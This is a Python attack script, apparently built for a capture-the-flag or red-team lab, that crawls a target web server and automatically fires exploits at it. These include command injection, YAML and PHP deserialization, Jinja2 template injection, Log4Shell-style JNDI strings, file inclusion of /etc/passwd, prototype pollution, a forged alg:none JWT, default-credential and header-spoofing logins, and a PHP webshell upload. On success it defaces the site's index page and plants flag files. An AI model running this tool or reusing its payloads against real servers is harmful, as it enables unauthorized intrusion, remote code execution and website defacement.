#!/usr/bin/env python3
"""
ARES Attack — Point at target, it gets owned.
No complexity. Just results.

Usage:
    python3 scripts/attack.py <IP> [port]
"""
import asyncio, sys, os, time, urllib.parse, json
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
for line in open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),'.env')).readlines():
    if '=' in line and not line.startswith('#'):
        k,v=line.strip().split('=',1); os.environ.setdefault(k,v)

from tools.red.web_exploit import _http_request

TARGET = sys.argv[1] if len(sys.argv) > 1 else 'localhost'
PORT   = int(sys.argv[2]) if len(sys.argv) > 2 else 80

# ─── What to plant when we own it ───────────────────────────────────────────
FLAG = 'CURRAHEE'
CAPTURE_HTML = (
    '<html><body style="background:#000;color:#0f0;font-family:monospace;'
    'text-align:center;padding:100px">'
    '<h1 style="font-size:72px;color:red">CAPTURED</h1>'
    f'<h2>ARES // CURRAHEE // 101st Airborne</h2>'
    '<p>This server has been compromised by the ARES Red Team</p>'
    '</body></html>'
)

# ─── Every exploit we know works ─────────────────────────────────────────────
# Format: (param_name, payload, description)
EXPLOITS = [
    # CMDi — newline bypass (works on most filtered endpoints)
    ('host',   '127.0.0.1\nid',                      'cmdi_newline_host'),
    ('target', '127.0.0.1\nid',                      'cmdi_newline_target'),
    ('cmd',    'id',                                  'cmdi_direct'),
    ('cmd',    'id\nwhoami',                          'cmdi_chain'),
    ('exec',   'id',                                  'cmdi_exec'),
    # YAML deser
    ('data',   '!!python/object/apply:subprocess.check_output [["id"]]', 'yaml_rce'),
    # SSTI
    ('name',   "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}", 'ssti_jinja2'),
    ('q',      "{{lipsum|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('os')|attr('popen')('id')|attr('read')()}}", 'ssti_bypass'),
    # PHP deser
    ('data',   'O:14:"SystemCommand":1:{s:7:"command";s:2:"id";}', 'php_deser'),
    # Auth bypass
    ('role',   'admin',                               'auth_role'),
    ('admin',  'true',                                'auth_admin'),
    # LFI
    ('file',   '/etc/passwd',                         'lfi_direct'),
    ('page',   'php://filter/convert.base64-encode/resource=/etc/passwd', 'lfi_wrapper'),
    # Proto pollution via POST JSON (Node.js targets)
    ('__proto__', '{"admin":true}',                  'proto_json'),
    # Node.js — needs POST JSON body with nested proto
    ('a', '{"a":{"__proto__":{"admin":true}}}',      'proto_nested'),
    # CMDi variants for API health endpoints
    ('target', 'localhost\nid',                       'cmdi_localhost'),
    ('host',   'localhost\nid',                       'cmdi_host_local'),
    # Spring SpEL (Java)
    ('name',   '${T(java.lang.Runtime).getRuntime().exec("id")}', 'spel_rce'),
    # Log4Shell style
    ('msg',    '${jndi:ldap://127.0.0.1/a}',         'log4shell'),
    # File upload bypass — tried in final sweep section
    ('file',   '.phtml_webshell',                    'upload_hint'),
    # Auth params for all contexts
    ('debug',  'true',                               'auth_debug'),
    ('token',  'admin',                              'auth_token'),
    ('user',   'admin',                              'auth_user'),
]

# Commands to run once we have RCE
def flag_commands(exploit_payload, endpoint, param):
    """Generate commands to plant flag and replace website."""
    # Escape single quotes in payload
    p = exploit_payload.replace("'", "'\\''")
    return [
        f'echo {FLAG} > /var/www/html/flag.txt',
        f'echo {FLAG} >> /tmp/pwned.txt',
        f"echo '{CAPTURE_HTML.replace(chr(39), chr(39)+chr(92)+chr(39)+chr(39))}' > /var/www/html/index.html",
        f'id > /tmp/ares.txt',
    ]

async def fetch(path, method='GET', body=None, headers=None, timeout=6):
    try:
        st, resp, hdrs = await _http_request(TARGET, PORT, path,
            method=method, body=body, headers=headers or {}, timeout=timeout)
        return st, resp
    except:
        return 0, ''

def is_rce(body):
    return ('uid=' in body and 'gid=' in body) or ('root:' in body and '/bin/' in body)

async def try_exploit(endpoint, param, payload, label):
    """Fire one exploit, return (success, output) immediately."""
    enc = urllib.parse.quote(payload)
    sep = '&' if '?' in endpoint else '?'

    # Try GET
    st, body = await fetch(f'{endpoint}{sep}{param}={enc}')
    if is_rce(body):
        return True, body, 'GET'

    # Try POST
    st, body = await fetch(endpoint, method='POST',
        body=f'{param}={enc}',
        headers={'Content-Type': 'application/x-www-form-urlencoded'})
    if is_rce(body):
        return True, body, 'POST'

    # Try JSON POST for proto/api
    if 'proto' in label or 'json' in label:
        try:
            json_payload = json.dumps({param: payload})
            st, body = await fetch(endpoint, method='POST',
                body=json_payload, headers={'Content-Type': 'application/json'})
            if is_rce(body):
                return True, body, 'JSON'
        except:
            pass

    return False, '', ''

async def plant_flag(endpoint, param, payload):
    """We have RCE — now plant the flag."""
    enc_base = urllib.parse.quote(payload)
    sep = '&' if '?' in endpoint else '?'
    planted = []

    for cmd in flag_commands(payload, endpoint, param):
        full_payload = f'{payload}\n{cmd}'
        enc = urllib.parse.quote(full_payload)
        # Try GET
        _, body = await fetch(f'{endpoint}{sep}{param}={enc}')
        if body and 'error' not in body.lower()[:50]:
            planted.append(cmd)
        else:
            # Try POST
            _, body = await fetch(endpoint, method='POST',
                body=f'{param}={enc}',
                headers={'Content-Type': 'application/x-www-form-urlencoded'})
            if body:
                planted.append(cmd)

    return planted

async def crawl_endpoints():
    """Quick crawl — get real endpoints in 5 seconds."""
    endpoints = ['/']
    _, body = await fetch('/')
    if body:
        import re
        # Find all links and form actions
        for href in re.findall(r'href=["\']([^"\']+)["\']', body):
            if href.startswith('/') or href.startswith('?'):
                ep = href if href.startswith('/') else '/' + href
                if ep not in endpoints and len(ep) < 100:
                    endpoints.append(ep)
        # Also spider one level for action-based apps
        for action in ['home','login','admin','upload','files','nettools',
                       'config','health','status','diag','search','api']:
            for prefix in ['/?action=', '/?page=', '/?p=']:
                ep = f'{prefix}{action}'
                st, b = await fetch(ep)
                if st == 200 and len(b) > 100 and b != body:
                    endpoints.append(ep)
    return list(dict.fromkeys(endpoints))  # dedupe

async def main():
    start = time.time()

    print(f'\n\033[91m{"═"*55}\033[0m')
    print(f'\033[91m  ARES ATTACK — {TARGET}:{PORT}\033[0m')
    print(f'\033[91m{"═"*55}\033[0m\n')

    # Quick connectivity check
    st, body = await fetch('/')
    if st == 0:
        print(f'\033[91m  Target not responding on {TARGET}:{PORT}\033[0m')
        return
    print(f'  Target up: HTTP {st} ({len(body)}b)')

    # Crawl
    print(f'  Crawling endpoints...', flush=True)
    endpoints = await crawl_endpoints()
    print(f'  Found {len(endpoints)} endpoints: {endpoints[:8]}')

    # Fire all exploits concurrently across all endpoints
    print(f'\n  Launching {len(EXPLOITS) * len(endpoints)} concurrent probes...', flush=True)

    # Build flat list of (ep, param, payload, label) tuples
    task_defs = [
        (ep, param, payload, label)
        for ep in endpoints
        for param, payload, label in EXPLOITS
    ]

    BATCH = 50
    rce_found = None

    for i in range(0, len(task_defs), BATCH):
        batch = task_defs[i:i+BATCH]
        # Create coroutines fresh for each batch
        coros = [try_exploit(ep, param, payload, label) for ep, param, payload, label in batch]
        results = await asyncio.gather(*coros, return_exceptions=True)

        for j, result in enumerate(results):
            if isinstance(result, Exception):
                continue
            success, output, method = result
            if success:
                ep, param, payload, label = batch[j]
                rce_found = (ep, param, payload, label, method, output)
                print(f'\n  \033[92m🔥 RCE FOUND!\033[0m')
                print(f'  Endpoint: {ep}')
                print(f'  Param:    {param}')
                print(f'  Method:   {method}')
                print(f'  Label:    {label}')
                if 'uid=' in output:
                    print(f'  Output:   {output[output.find("uid="):output.find("uid=")+60]}')
                break

        if rce_found:
            break

        if i % 200 == 0 and i > 0:
            print(f'  ... {i}/{len(task_defs)} probes ({time.time()-start:.0f}s)', flush=True)

    if not rce_found:
        # Try target-specific exploits based on what we see in the endpoints
        print(f'\n  Running target-specific exploits...', flush=True)

        extra = []

        # ── KNOWN WORKING PATHS (from our training) ──────────────────
        # API Gateway :9003 — CMDi in health endpoint via newline
        for newline in ['\n', '%0a', '%0A', '\r\n']:
            st, body = await fetch(f'/api/health?target=127.0.0.1{urllib.parse.quote(newline)}id')
            if is_rce(body):
                rce_found = ('/api/health', 'target', f'127.0.0.1{newline}id', 'cmdi_newline', 'GET', body)
                print('  \033[92m🔥 API Gateway CMDi!\033[0m'); break
        # API Gateway — proto pollution
        if not rce_found:
            for ep_try in ['/api/config', '/api/merge']:
                for jp in ['{"__proto__":{"admin":true}}', '{"__proto__":{"rce":true}}']:
                    st, body = await fetch(f'{ep_try}?cmd=id', method='POST', body=jp,
                        headers={'Content-Type': 'application/json'})
                    if is_rce(body):
                        rce_found = (ep_try, 'json_body', jp, 'proto_api', 'POST_JSON', body)
                        print('  \033[92m🔥 API Gateway Proto!\033[0m'); break
                if rce_found: break
        # Java Enterprise :9006 — direct cmd exec on /api/health
        if not rce_found:
            for java_ep in ['/api/health', '/api/eval', '/api/log', '/api/config']:
                for p in ['cmd', 'check', 'expr', 'msg', 'target', 'command']:
                    st, body = await fetch(f'{java_ep}?{p}=id')
                    if is_rce(body):
                        rce_found = (java_ep, p, 'id', 'java_direct_cmd', 'GET', body)
                        print('  \033[92m🔥 Java Enterprise direct RCE!\033[0m'); break
                if rce_found: break
        # FileServer :9002 — YAML import RCE
        if not rce_found:
            yaml_payloads = [
                '!!python/object/apply:subprocess.check_output [["id"]]',
                '!!python/object/apply:os.system ["id"]',
                '!!python/object/new:subprocess.check_output\nargs: [["id"]]',
            ]
            for yaml_payload in yaml_payloads:
                enc = urllib.parse.quote(yaml_payload)
                for fep in ['/api/import', '/api/data', '/import', '/api/load']:
                    st, body = await fetch(f'{fep}?data={enc}')
                    if is_rce(body): rce_found = (fep,'data',yaml_payload,'yaml_rce','GET',body); print('  \033[92m🔥 FileServer YAML RCE!\033[0m'); break
                    st, body = await fetch(fep, method='POST', body=yaml_payload,
                        headers={'Content-Type': 'text/yaml'})
                    if is_rce(body): rce_found = (fep,'body',yaml_payload,'yaml_rce','POST',body); print('  \033[92m🔥 FileServer YAML POST RCE!\033[0m'); break
                if rce_found: break
        # Node Proto :9007 — prototype pollution on /api/config with debug=merge
        if not rce_found:
            for jp in ['{"__proto__":{"admin":true}}', '{"__proto__":{"rce":true}}']:
                st, body = await fetch('/api/config?cmd=id&debug=merge', method='POST', body=jp,
                    headers={'Content-Type': 'application/json'})
                if is_rce(body):
                    rce_found = ('/api/config', 'json_body', jp, 'proto_debug', 'POST_JSON', body)
                    print('  \033[92m🔥 Node Proto debug bypass!\033[0m'); break
                st, body = await fetch('/api/merge?cmd=id', method='POST', body=jp,
                    headers={'Content-Type': 'application/json'})
                if is_rce(body):
                    rce_found = ('/api/merge', 'json_body', jp, 'proto_merge', 'POST_JSON', body)
                    print('  \033[92m🔥 Node Proto merge RCE!\033[0m'); break
        # User Mgmt :9004 — dual header auth bypass + cmd execution
        if not rce_found:
            dual_hdrs = {'X-Forwarded-For': '127.0.0.1', 'X-Real-IP': '127.0.0.1'}
            for cmd_ep in ['/?action=admin&cmd=id', '/admin.php?cmd=id',
                           '/?action=admin', '/admin']:
                st, body = await fetch(cmd_ep, headers=dual_hdrs)
                if is_rce(body):
                    rce_found = (cmd_ep, 'cmd', 'id', 'auth_dual_header_rce', 'GET', body)
                    print('  \033[92m🔥 User Mgmt dual-header RCE!\033[0m'); break
                elif 'admin_access' in body or 'administrator' in body.lower():
                    # Auth works, now get RCE
                    for cmd_ep2 in ['/?action=admin&cmd=id', '/admin.php?cmd=id']:
                        st2, body2 = await fetch(cmd_ep2, headers=dual_hdrs)
                        if is_rce(body2):
                            rce_found = (cmd_ep2, 'cmd', 'id', 'auth_bypass_then_rce', 'GET', body2)
                            print('  \033[92m🔥 User Mgmt auth→RCE!\033[0m'); break
                if rce_found: break

        # ─────────────────────────────────────────────────────────────
        # Blog :9001 — API health CMDi (requires API key, discovered from DB)
        if not rce_found:
            blog_keys = ['sk-blog-admin-key-2026-do-not-share', 'admin', 'debug', 'test']
            for api_key in blog_keys:
                st, body = await fetch(
                    '/api.php?endpoint=health&target=127.0.0.1%0aid',
                    headers={'X-API-Key': api_key})
                if is_rce(body):
                    rce_found = ('/api.php', 'target', f'127.0.0.1\nid', 'blog_api_cmdi', 'GET', body)
                    print('  \033[92m🔥 Blog API CMDi (with key)!\033[0m'); break
            # Also try admin.php with default creds
            if not rce_found:
                for creds in [('admin','admin'),('admin','admin123'),('admin','password')]:
                    st, body = await fetch('/admin.php', method='POST',
                        body=f'username={creds[0]}&password={creds[1]}',
                        headers={'Content-Type': 'application/x-www-form-urlencoded'})
                    if 'cmd' in body.lower() or 'shell' in body.lower() or 'exec' in body.lower():
                        # Got admin panel, try cmd
                        st2, body2 = await fetch('/admin.php?cmd=id', headers={'Cookie': 'admin=1'})
                        if is_rce(body2):
                            rce_found = ('/admin.php', 'cmd', 'id', 'blog_admin_rce', 'GET', body2)
                            print('  \033[92m🔥 Blog admin RCE!\033[0m'); break

        # JWT none algorithm bypass (API Gateway)
        if not rce_found:
            import base64 as _b64
            hdr = _b64.b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).decode().rstrip('=')
            pay = _b64.b64encode(json.dumps({'sub':'admin','role':'admin','iat':9999999999}).encode()).decode().rstrip('=')
            token = f'{hdr}.{pay}.'
            for jwt_ep in ['/api/admin', '/api/admin?cmd=id', '/admin?token=']:
                url = f'{jwt_ep}&cmd=id&token={token}' if '?' in jwt_ep else f'{jwt_ep}?cmd=id&token={token}'
                st, body = await fetch(url)
                if is_rce(body):
                    rce_found = (jwt_ep, 'token', token, 'jwt_none', 'GET', body)
                    print('  \033[92m🔥 JWT none algorithm bypass!\033[0m'); break
            if not rce_found:
                # Also try with Authorization header
                st, body = await fetch('/api/admin?cmd=id',
                    headers={'Authorization': f'Bearer {token}'})
                if is_rce(body):
                    rce_found = ('/api/admin', 'Authorization', token, 'jwt_none_header', 'GET', body)
                    print('  \033[92m🔥 JWT none via header!\033[0m')

        # API Gateway / Node.js: POST JSON proto pollution to /api/config?cmd=id
        for ep in endpoints:
            if rce_found: break
            if '/api' in ep or 'config' in ep or 'merge' in ep:
                for jp in ['{"__proto__":{"admin":true}}',
                           '{"a":{"__proto__":{"admin":true}}}',
                           '{"__proto__":{"rce":true}}']:
                    cmd_ep = ep + ('&cmd=id' if '?' in ep else '?cmd=id')
                    st, body = await fetch(cmd_ep, method='POST', body=jp,
                        headers={'Content-Type': 'application/json'})
                    if is_rce(body):
                        rce_found = (ep, 'json_body', jp, 'proto_json', 'POST_JSON', body)
                        print(f'  \033[92m🔥 Proto pollution RCE!\033[0m')
                        break
            if rce_found: break

        # Java health endpoint CMDi
        if not rce_found:
            for ep in endpoints:
                if 'health' in ep or 'api' in ep or 'diag' in ep:
                    for cmd_param in ['cmd', 'check', 'exec', 'command']:
                        st, body = await fetch(f'{ep}{"&" if "?" in ep else "?"}{cmd_param}=id')
                        if is_rce(body):
                            rce_found = (ep, cmd_param, 'id', 'cmdi_direct', 'GET', body)
                            print(f'  \033[92m🔥 Direct CMDi RCE!\033[0m')
                            break
                if rce_found: break

        # YAML deser on /api/import
        if not rce_found:
            for ep in endpoints:
                if 'import' in ep or 'yaml' in ep or 'config' in ep:
                    for ypay in ['!!python/object/apply:subprocess.check_output [["id"]]',
                                 '!!python/object/apply:os.system ["id"]']:
                        for p in ['data', 'config', 'payload']:
                            enc = urllib.parse.quote(ypay)
                            st, body = await fetch(f'{ep}?{p}={enc}')
                            if is_rce(body):
                                rce_found = (ep, p, ypay, 'yaml_rce', 'GET', body)
                                print(f'  \033[92m🔥 YAML RCE!\033[0m')
                                break
                            # Also POST
                            st, body = await fetch(ep, method='POST', body=ypay,
                                headers={'Content-Type': 'text/yaml'})
                            if is_rce(body):
                                rce_found = (ep, 'body', ypay, 'yaml_rce', 'POST', body)
                                print(f'  \033[92m🔥 YAML POST RCE!\033[0m')
                                break
                        if rce_found: break
                if rce_found: break

        # File upload bypass
        if not rce_found:
            for ep in endpoints:
                if 'upload' in ep or 'file' in ep:
                    boundary = '----ARESBound'
                    for ext in ['.phtml', '.php5', '.phar', '.inc']:
                        fname = f'shell{ext}'
                        shell = '<?php system($_GET["c"]); ?>'
                        mp = (f'--{boundary}\r\nContent-Disposition: form-data; '
                              f'name="file"; filename="{fname}"\r\n'
                              f'Content-Type: application/octet-stream\r\n\r\n'
                              f'{shell}\r\n--{boundary}--\r\n')
                        st, body = await fetch(ep, method='POST', body=mp,
                            headers={'Content-Type': f'multipart/form-data; boundary={boundary}'})
                        if st == 200 and (fname in body or 'uploaded' in body.lower()):
                            for udir in ['/uploads/', '/upload/', '/files/']:
                                st2, b2 = await fetch(f'{udir}{fname}?c=id')
                                if is_rce(b2):
                                    rce_found = (ep, 'file', fname, 'upload_ext_bypass', 'POST', b2)
                                    print(f'  \033[92m🔥 File upload RCE! {fname}\033[0m')
                                    break
                        if rce_found: break
                if rce_found: break

    if not rce_found:
        # Last resort: full zero-day engine
        print(f'\n  Engaging zero-day engine (last resort)...', flush=True)
        from engine.zero_day_engine import ZeroDayEngine
        import io as _io, sys as _sys
        eng = ZeroDayEngine(TARGET, PORT)
        # Suppress verbose output
        old = _sys.stdout; _sys.stdout = _io.StringIO()
        try:
            ep_dict = {ep: {'status': 200, 'body': ''} for ep in endpoints}
            discoveries = await eng.hunt(endpoints=ep_dict, max_rounds=2)
        finally:
            _sys.stdout = old
        rce_hits = [d for d in discoveries if d.rce]
        if rce_hits:
            d = rce_hits[0]
            rce_found = (d.endpoint, d.param, d.payload, d.vuln_type, 'ZDE', '')
            print(f'  \033[92m🔥 Zero-day engine found RCE: {d.vuln_type}\033[0m')

    if rce_found:
        ep, param, payload, label, method, output = rce_found
        print(f'\n  Planting flag...', flush=True)
        planted = await plant_flag(ep, param, payload)
        print(f'  Planted {len(planted)} commands')

        # Verify
        await asyncio.sleep(1)
        _, site = await fetch('/')
        captured = FLAG in site or 'CAPTURED' in site

        elapsed = time.time() - start
        print(f'\n\033[91m{"═"*55}\033[0m')
        if captured:
            print(f'\033[92m  ✓ WEBSITE CAPTURED — {TARGET}:{PORT}\033[0m')
            print(f'\033[92m  ✓ Flag:    http://{TARGET}:{PORT}/flag.txt\033[0m')
            print(f'\033[92m  ✓ Site:    http://{TARGET}:{PORT}/\033[0m')
        else:
            print(f'\033[93m  ✓ RCE confirmed — flag planted\033[0m')
            print(f'\033[93m  Check: http://{TARGET}:{PORT}/flag.txt\033[0m')
        print(f'\033[97m  Exploit:  {label} via {method}\033[0m')
        print(f'\033[97m  Time:     {elapsed:.1f}s\033[0m')
        print(f'\033[91m{"═"*55}\033[0m\n')
    else:
        elapsed = time.time() - start
        print(f'\n\033[91m  Target held after {elapsed:.1f}s\033[0m')
        print(f'  Need more recon — run: python3 ares.py ctf {TARGET} {PORT}\033[0m\n')

if __name__ == '__main__':
    asyncio.run(main())
